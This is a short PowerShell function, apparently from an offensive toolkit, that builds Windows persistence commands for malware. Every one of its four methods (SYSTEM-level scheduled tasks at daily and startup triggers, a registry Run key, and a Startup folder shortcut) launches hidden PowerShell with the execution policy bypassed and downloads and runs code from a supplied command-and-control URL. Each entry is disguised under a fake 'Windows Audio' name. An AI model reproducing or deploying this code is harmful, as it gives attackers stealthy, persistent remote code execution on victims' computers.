function Add-Persistence {
    param([string]$C2Url)
    
    $methods = @()
    
    # Scheduled Tasks
    $methods += @{
        Name = "Scheduled Task (Daily)"
        Command = "schtasks /create /tn `"WindowsAudioService`" /tr `"powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -Command `\`"iex (New-Object Net.WebClient).DownloadString('$C2Url')\`"`" /sc DAILY /st 00:00 /ru SYSTEM /rl HIGHEST /f"
    }
    
    $methods += @{
        Name = "Scheduled Task (Startup)" 
        Command = "schtasks /create /tn `"WindowsAudioStartup`" /tr `"powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -Command `\`"iex (New-Object Net.WebClient).DownloadString('$C2Url')\`"`" /sc ONSTART /ru SYSTEM /rl HIGHEST /f"
    }
    
    # Registry
    $methods += @{
        Name = "Registry Run Key"
        Command = "reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v WindowsAudio /t REG_SZ /d `"powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -Command `\`"iex (New-Object Net.WebClient).DownloadString('$C2Url')\`"`" /f"
    }
    
    # Startup Folder
    $methods += @{
        Name = "Startup Folder Shortcut"
        Command = @'
$WshShell = New-Object -ComObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut("$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\Windows Audio.lnk")
$Shortcut.TargetPath = 'powershell.exe'
$Shortcut.Arguments = '-ExecutionPolicy Bypass -WindowStyle Hidden -Command "iex (New-Object Net.WebClient).DownloadString(''$C2Url'')"'
$Shortcut.Save()
'@
    }
    
    return $methods
}
